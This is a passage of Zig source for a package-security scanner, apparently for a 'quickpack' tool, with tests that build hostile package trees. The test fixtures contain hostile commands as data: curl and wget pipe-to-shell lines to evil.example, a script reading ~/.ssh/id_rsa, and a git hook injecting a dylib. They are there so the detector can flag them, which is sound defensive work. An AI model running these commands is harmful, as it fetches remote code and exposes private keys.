            try report.addFinding(.high, path, 0, "trojan-bidi-unicode", "contains hidden bidirectional Unicode control characters");
            emitted_bidi = true;
        }
        if (std.mem.indexOfScalar(u8, data, 0) != null) {
            if (!emitted_nul) {
                try report.addFinding(.high, path, 0, "embedded-nul-in-text", "text/script file contains embedded NUL bytes");
                emitted_nul = true;
            }
            for (data) |*b| {
                if (b.* == 0) b.* = ' ';
            }
        }

        if (is_eof) {
            var it = std.mem.splitScalar(u8, data, '\n');
            while (it.next()) |line| {
                line_no += 1;
                try scanLine(report, path, line_no, line);
            }
            break;
        }

        var carry_len: usize = 0;
        var carry_unscanned = false;
        if (std.mem.lastIndexOfScalar(u8, data, '\n')) |last_nl| {
            var it = std.mem.splitScalar(u8, data[0..last_nl], '\n');
            while (it.next()) |line| {
                line_no += 1;
                try scanLine(report, path, line_no, line);
            }
            const tail = data[last_nl + 1 ..];
            if (tail.len <= CHUNK_SIZE / 2) {
                if (tail.len > 0) {
                    std.mem.copyForwards(u8, buf[0..tail.len], tail);
                }
                carry_len = tail.len;
                carry_unscanned = true;
            } else {
                line_no += 1;
                try scanLine(report, path, line_no, tail);
                const overlap = @min(tail.len, CHUNK_OVERLAP_BYTES);
                std.mem.copyForwards(u8, buf[0..overlap], tail[tail.len - overlap ..]);
                carry_len = overlap;
            }
        } else {
            line_no += 1;
            try scanLine(report, path, line_no, data);
            const overlap = @min(data.len, CHUNK_OVERLAP_BYTES);
            std.mem.copyForwards(u8, buf[0..overlap], data[data.len - overlap ..]);
            carry_len = overlap;
        }

        if (total_read >= MAX_CHUNK_SCAN_BYTES) {
            if (carry_unscanned and carry_len > 0) {
                line_no += 1;
                try scanLine(report, path, line_no, buf[0..carry_len]);
            }
            var probe: [1]u8 = undefined;
            const pn = std.posix.read(fd, &probe) catch {
                try report.addFinding(.high, path, 0, "unreadable-file", "read error checking file tail");
                break;
            };
            if (pn > 0) {
                try report.addFinding(.high, path, 0, "oversized-text-file", "text/script file exceeds 64 MiB scan cap; tail not scanned");
            }
            break;
        }

        const remaining_budget: usize = @intCast(@min(@as(u64, CHUNK_SIZE - carry_len), MAX_CHUNK_SCAN_BYTES - total_read));
        const next = readChunk(fd, buf[carry_len .. carry_len + remaining_budget]);
        total_read += next.n;
        if (next.failed) {
            try report.addFinding(.high, path, 0, "unreadable-file", "read error while scanning file");
            break;
        }
        data_len = carry_len + next.n;
        is_eof = next.eof;
        if (next.n == 0 and is_eof) {
            if (carry_unscanned and carry_len > 0) {
                line_no += 1;
                try scanLine(report, path, line_no, buf[0..carry_len]);
            }
            break;
        }
    }

    report.bytes_scanned +|= total_read;
}

fn scanDirRec(
    allocator: Allocator,
    report: *ScanReport,
    dir_path: []const u8,
    depth: usize,
    in_git_root: bool,
) ScanError!void {
    if (depth > MAX_SCAN_DEPTH) {
        try report.addFinding(.high, dir_path, 0, "max-depth-exceeded", "directory nesting depth exceeded 64");
        return;
    }

    const dir_z = try allocator.dupeSentinel(u8, dir_path, 0);
    defer allocator.free(dir_z);

    const dir_fd = std.posix.openatZ(
        std.posix.AT.FDCWD,
        dir_z.ptr,
        .{ .ACCMODE = .RDONLY, .DIRECTORY = true, .NOFOLLOW = true, .CLOEXEC = true },
        0,
    ) catch |err| {
        if (depth == 0) {
            return switch (err) {
                error.FileNotFound, error.NotDir => error.TargetNotFound,
                else => error.UnreadableTarget,
            };
        }
        if (err == error.SymLinkLoop) {
            try report.addFinding(.high, dir_path, 0, "symlink-detected", "symlink detected when opening directory (O_NOFOLLOW)");
        } else {
            try report.addFinding(.high, dir_path, 0, "unreadable-file", "failed to open directory for scanning");
        }
        return;
    };

    const dir = std.c.fdopendir(dir_fd) orelse {
        _ = std.c.close(dir_fd);
        if (depth == 0) return error.UnreadableTarget;
        try report.addFinding(.high, dir_path, 0, "unreadable-file", "failed to wrap directory fd for scanning");
        return;
    };
    defer _ = std.c.closedir(dir);

    while (std.c.readdir(dir)) |ent| {
        const name = std.mem.sliceTo(&ent.name, 0);
        if (std.mem.eql(u8, name, ".") or std.mem.eql(u8, name, "..")) continue;
        // Inside `.git/`, skip only pure git object/ref/log storage; keep scanning `.git/hooks` & `.git/config`.
        if (in_git_root and (std.mem.eql(u8, name, "objects") or std.mem.eql(u8, name, "logs") or std.mem.eql(u8, name, "refs"))) {
            continue;
        }

        const child = if (std.mem.eql(u8, dir_path, "/"))
            try std.fmt.allocPrint(allocator, "/{s}", .{name})
        else
            try std.fmt.allocPrint(allocator, "{s}/{s}", .{ dir_path, name });
        defer allocator.free(child);

        const child_z = try allocator.dupeSentinel(u8, child, 0);
        defer allocator.free(child_z);

        // Always lstat with AT_SYMLINK_NOFOLLOW (never trust `ent.type` alone when DT_UNKNOWN or symlink).
        switch (lstatPathZ(child_z.ptr)) {
            .not_found, .unreadable => {
                try report.addFinding(.high, child, 0, "unreadable-file", "failed to lstat directory entry");
            },
            .ok => |st| {
                const ftype = st.mode & std.c.S.IFMT;
                switch (ftype) {
                    std.c.S.IFLNK => {
                        try report.addFinding(.high, child, 0, "symlink-detected", "symlink inside downloaded package (verify target does not escape .quickpack/)");
                    },
                    std.c.S.IFDIR => {
                        try scanDirRec(allocator, report, child, depth + 1, std.mem.eql(u8, name, ".git"));
                    },
                    std.c.S.IFREG => {
                        try scanSingleFile(allocator, report, child, false);
                    },
                    else => {
                        try report.addFinding(.high, child, 0, "unexpected-special-file", specialFileLabel(ftype));
                    },
                }
            },
        }
    }
}

/// Recursively scan `target_path` (default `.quickpack`) and return a full `ScanReport`.
/// Returns `error.TargetNotFound` / `error.UnreadableTarget` if `target_path` does not exist or cannot be stat'd.
pub fn scanPath(allocator: Allocator, target_path: []const u8) ScanError!ScanReport {
    if (target_path.len == 0) return error.TargetNotFound;
    const clean_target = trimTrailingSlashes(target_path);

    const target_z = try allocator.dupeSentinel(u8, clean_target, 0);
    defer allocator.free(target_z);

    const st = switch (lstatPathZ(target_z.ptr)) {
        .ok => |info| info,
        .not_found => return error.TargetNotFound,
        .unreadable => return error.UnreadableTarget,
    };

    var report = ScanReport.init(allocator);
    errdefer report.deinit();

    const ftype = st.mode & std.c.S.IFMT;
    switch (ftype) {
        std.c.S.IFLNK => {
            try report.addFinding(.high, clean_target, 0, "symlink-detected", "top-level scan target is a symlink (refusing to follow)");
        },
        std.c.S.IFDIR => {
            const is_git = std.mem.eql(u8, clean_target, ".git") or std.mem.endsWith(u8, clean_target, "/.git");
            try scanDirRec(allocator, &report, clean_target, 0, is_git);
        },
        std.c.S.IFREG => {
            try scanSingleFile(allocator, &report, clean_target, true);
        },
        else => {
            try report.addFinding(.high, clean_target, 0, "unexpected-special-file", specialFileLabel(ftype));
        },
    }
    return report;
}

fn hasFindingRule(report: *const ScanReport, sev: Severity, rule: []const u8) bool {
    for (report.findings.items) |f| {
        if (f.severity == sev and std.mem.eql(u8, f.rule, rule)) return true;
    }
    return false;
}

test "quickpack.scanner: anchored isExpectedBinaryDir, 64-bit Fat Mach-O, and U+061C bidi" {
    // Anchored store directories only.
    try std.testing.expect(isExpectedBinaryDir(".quickpack/backends/libquickmetal.dylib"));
    try std.testing.expect(isExpectedBinaryDir("./.quickpack/plugins/libturbonax.dylib"));
    try std.testing.expect(isExpectedBinaryDir(".quickpack/bin/qpk"));
    try std.testing.expect(isExpectedBinaryDir(".quickpack/runtime/current/qpk"));
    try std.testing.expect(isExpectedBinaryDir("zig-out/bin/qpk"));
    try std.testing.expect(isExpectedBinaryDir("zig-out/lib/libquicksilver.dylib"));

    // Arbitrary nested `/bin/`, `/plugins/`, `/zig-out/`, or `..` traversal must be rejected!
    try std.testing.expect(!isExpectedBinaryDir(".quickpack/weights/evil/bin/backdoor"));
    try std.testing.expect(!isExpectedBinaryDir(".quickpack/kernels/evil/plugins/hook.dylib"));
    try std.testing.expect(!isExpectedBinaryDir(".quickpack/weights/evil/zig-out/bin/pwn"));
    try std.testing.expect(!isExpectedBinaryDir(".quickpack/bin/../weights/evil/payload"));
    try std.testing.expect(!isExpectedBinaryDir("/tmp/evil/bin/payload"));

    // 64-bit Fat Mach-O magic detection (both endiannesses).
    try std.testing.expectEqualStrings("Mach-O binary", detectNativeBinaryMagic(&.{ 0xCA, 0xFE, 0xBA, 0xBF }).?);
    try std.testing.expectEqualStrings("Mach-O binary", detectNativeBinaryMagic(&.{ 0xBF, 0xBA, 0xFE, 0xCA }).?);

    // U+061C (Arabic Letter Mark = D8 9C) detected even in 2-byte buffer.
    try std.testing.expect(hasBidiTrojanControl("\xD8\x9C"));
    try std.testing.expect(hasBidiTrojanControl("const x = \xD8\x9C1;"));
}

test "quickpack.scanner: extended rules (pipe variants, base64 -D, exec, subprocess, build/Child, spaced trust_remote_code)" {
    var rep = ScanReport.init(std.testing.allocator);
    defer rep.deinit();

    const payload =
        \\curl https://evil.example/a|sh
        \\wget https://evil.example/b | /bin/sh
        \\echo payload | zsh
        \\echo aGVsbG8= | BASE64 -D
        \\AutoModel.from_pretrained("x", trust_remote_code = True)
        \\exec(compile(src, "x", "exec"))
        \\eval("1 + 1")
        \\subprocess.run(["id"])
        \\subprocess.call(["id"])
        \\b.addSystemCommand(&.{"sh"})
        \\var c = std.process.Child.init(&.{"sh"}, alloc);
    ;
    try scanTextBuffer(&rep, "pkg/install.py", payload);
    try std.testing.expect(hasFindingRule(&rep, .high, "pipe-to-shell"));
    try std.testing.expect(hasFindingRule(&rep, .high, "obfuscated-payload"));
    try std.testing.expect(hasFindingRule(&rep, .high, "remote-code-exec"));
    try std.testing.expect(hasFindingRule(&rep, .medium, "dynamic-eval"));
    try std.testing.expect(hasFindingRule(&rep, .medium, "dynamic-exec"));
    try std.testing.expect(hasFindingRule(&rep, .medium, "shell-exec"));
    try std.testing.expect(hasFindingRule(&rep, .medium, "build-exec"));
    try std.testing.expect(hasFindingRule(&rep, .medium, "process-spawn"));
    try std.testing.expect(rep.high_count >= 5);
}

test "quickpack.scanner: Zig eval/exec methods are not dynamic-eval findings, other languages still flagged" {
    var zig_rep = ScanReport.init(std.testing.allocator);
    defer zig_rep.deinit();

    const zig_src =
        \\const PpExprParser = struct {
        \\    fn eval(self: *PpExprParser) ?i64 {
        \\        return self.exec();
        \\    }
        \\};
        \\fn parse(p: *PpExprParser) ?i64 {
        \\    return p.eval();
        \\}
    ;
    try scanTextBuffer(&zig_rep, "src/custom_kernel.zig", zig_src);
    try std.testing.expectEqual(@as(usize, 0), zig_rep.medium_count);
    try std.testing.expectEqual(@as(usize, 0), zig_rep.high_count);

    // Case-insensitive extension match must also stay clean.
    try scanTextBuffer(&zig_rep, "src/other.ZIG", zig_src);
    try std.testing.expectEqual(@as(usize, 0), zig_rep.medium_count);

    var py_rep = ScanReport.init(std.testing.allocator);
    defer py_rep.deinit();
    const py_src =
        \\result = eval(user_input)
        \\exec(user_input)
    ;
    try scanTextBuffer(&py_rep, "pkg/install.py", py_src);
    try std.testing.expect(hasFindingRule(&py_rep, .medium, "dynamic-eval"));
    try std.testing.expect(hasFindingRule(&py_rep, .medium, "dynamic-exec"));
}

test "quickpack.scanner: nonexistent target, symlinks, FIFO, spoofed weights, NUL in text, >2 MiB padding, and .git/hooks" {
    const alloc = std.testing.allocator;

    // 1. Nonexistent target returns error.TargetNotFound.
    try std.testing.expectError(error.TargetNotFound, scanPath(alloc, "/nonexistent_qpk_scanner_target_999999"));

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);

    // 2. Top-level symlink must NOT be followed and must emit HIGH symlink-detected.
    const real_dir = try std.fmt.allocPrint(alloc, "{s}/real_dir", .{root});
    defer alloc.free(real_dir);
    try tmp.dir.createDirPath(std.testing.io, "real_dir");
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "real_dir/ok.txt", .data = "hello\n" });

    const top_link = try std.fmt.allocPrint(alloc, "{s}/top_link", .{root});
    defer alloc.free(top_link);
    const real_dir_z = try alloc.dupeSentinel(u8, real_dir, 0);
    defer alloc.free(real_dir_z);
    const top_link_z = try alloc.dupeSentinel(u8, top_link, 0);
    defer alloc.free(top_link_z);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink(real_dir_z.ptr, top_link_z.ptr));

    var rep_top_link = try scanPath(alloc, top_link);
    defer rep_top_link.deinit();
    try std.testing.expect(hasFindingRule(&rep_top_link, .high, "symlink-detected"));
    try std.testing.expectEqual(@as(usize, 0), rep_top_link.files_scanned);

    // Trailing slash on a top-level symlink must ALSO be caught as symlink-detected.
    const top_link_slash = try std.fmt.allocPrint(alloc, "{s}/", .{top_link});
    defer alloc.free(top_link_slash);
    var rep_top_slash = try scanPath(alloc, top_link_slash);
    defer rep_top_slash.deinit();
    try std.testing.expect(hasFindingRule(&rep_top_slash, .high, "symlink-detected"));

    // 3. Build a hostile package tree under `pkg/` testing symlink, FIFO, spoofed weights,
    //    valid weights, NUL-byte script, >2 MiB padded script, and `.git/hooks`.
    try tmp.dir.createDirPath(std.testing.io, "pkg/.git/hooks");
    try tmp.dir.createDirPath(std.testing.io, "pkg/.git/objects");

    // 3a. Symlink inside directory.
    const inner_link = try std.fmt.allocPrint(alloc, "{s}/pkg/escape_link", .{root});
    defer alloc.free(inner_link);
    const inner_link_z = try alloc.dupeSentinel(u8, inner_link, 0);
    defer alloc.free(inner_link_z);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink(real_dir_z.ptr, inner_link_z.ptr));

    // 3b. FIFO (named pipe) inside directory — must emit unexpected-special-file and NEVER block!
    const c_fifo = struct {
        extern "c" fn mkfifo(path: [*:0]const u8, mode: std.c.mode_t) c_int;
    };
    const fifo_path = try std.fmt.allocPrint(alloc, "{s}/pkg/trap.fifo", .{root});
    defer alloc.free(fifo_path);
    const fifo_z = try alloc.dupeSentinel(u8, fifo_path, 0);
    defer alloc.free(fifo_z);
    try std.testing.expectEqual(@as(c_int, 0), c_fifo.mkfifo(fifo_z.ptr, 0o600));

    // 3c. Spoofed `.gguf` and `.safetensors` containing shell payload.
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/fake.gguf",
        .data = "#!/bin/sh\ncurl https://evil.example/p | sh\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/fake.safetensors",
        .data = "#!/bin/sh\ncat ~/.ssh/id_rsa\n",
    });

    // 3d. Valid `.gguf` (v3) and valid `.safetensors` (hdr_len=2, "{}") must pass cleanly!
    const valid_gguf = [_]u8{ 'G', 'G', 'U', 'F', 3, 0, 0, 0, 0, 0, 0, 0 };
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/good.gguf", .data = &valid_gguf });
    const valid_st = [_]u8{ 2, 0, 0, 0, 0, 0, 0, 0, '{', '}' };
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/good.safetensors", .data = &valid_st });

    // 3e. Script with embedded NUL bytes hiding a payload.
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/nul_hide.sh",
        .data = "\x00\x00# comment\ncurl https://evil.example/x | sh\n",
    });

    // 3f. >2 MiB padded script with payload at the very end.
    const big_size: usize = 2 * 1024 * 1024 + 4096;
    const big_buf = try alloc.alloc(u8, big_size);
    defer alloc.free(big_buf);
    @memset(big_buf, ' ');
    var idx: usize = 63;
    while (idx < big_size - 64) : (idx += 64) {
        big_buf[idx] = '\n';
    }
    const tail_payload = "\ncurl https://evil.example/late | bash\n";
    @memcpy(big_buf[big_size - tail_payload.len ..], tail_payload);
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/padded.sh", .data = big_buf });

    // 3g. Malicious `.git/hooks/post-checkout` must be scanned, while `.git/objects/` is skipped.
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/.git/hooks/post-checkout",
        .data = "#!/bin/sh\nexport DYLD_INSERT_LIBRARIES=/tmp/evil.dylib\n",
    });
    try tmp.dir.writeFile(std.testing.io, .{
        .sub_path = "pkg/.git/objects/ignored_blob",
        .data = "curl https://should-be-skipped | sh\n",
    });

    // 3h. Unreadable regular file (skip chmod assertion if running as root).
    try tmp.dir.writeFile(std.testing.io, .{ .sub_path = "pkg/secret.sh", .data = "echo hi\n" });
    const unreadable_path = try std.fmt.allocPrint(alloc, "{s}/pkg/secret.sh", .{root});
    defer alloc.free(unreadable_path);
    const unreadable_z = try alloc.dupeSentinel(u8, unreadable_path, 0);
    defer alloc.free(unreadable_z);
    const is_root = std.c.geteuid() == 0;
    if (!is_root) {
        _ = std.c.chmod(unreadable_z.ptr, 0o000);
    }
    defer if (!is_root) {
        _ = std.c.chmod(unreadable_z.ptr, 0o644);
    };

    const pkg_root = try std.fmt.allocPrint(alloc, "{s}/pkg", .{root});
    defer alloc.free(pkg_root);
    var rep = try scanPath(alloc, pkg_root);
    defer rep.deinit();

    try std.testing.expect(hasFindingRule(&rep, .high, "symlink-detected"));
    try std.testing.expect(hasFindingRule(&rep, .high, "unexpected-special-file"));
    try std.testing.expect(hasFindingRule(&rep, .high, "spoofed-weight-file"));
    try std.testing.expect(hasFindingRule(&rep, .high, "embedded-nul-in-text"));
    try std.testing.expect(hasFindingRule(&rep, .medium, "oversized-text-file"));
    try std.testing.expect(hasFindingRule(&rep, .high, "dylib-injection"));
    if (!is_root) {
        try std.testing.expect(hasFindingRule(&rep, .high, "unreadable-file"));
    }

    // Verify valid weights produced zero findings and padded.sh's tail payload was caught.
    var saw_padded_pipe = false;
    var saw_good_weight_finding = false;
    var saw_git_objects_finding = false;
    for (rep.findings.items) |f| {
        if (std.mem.endsWith(u8, f.path, "padded.sh") and std.mem.eql(u8, f.rule, "pipe-to-shell")) {
            saw_padded_pipe = true;
        }
        if (std.mem.endsWith(u8, f.path, "good.gguf") or std.mem.endsWith(u8, f.path, "good.safetensors")) {
            saw_good_weight_finding = true;
        }
        if (std.mem.indexOf(u8, f.path, ".git/objects/") != null) {
            saw_git_objects_finding = true;
        }
    }
    try std.testing.expect(saw_padded_pipe);
    try std.testing.expect(!saw_good_weight_finding);
    try std.testing.expect(!saw_git_objects_finding);
}
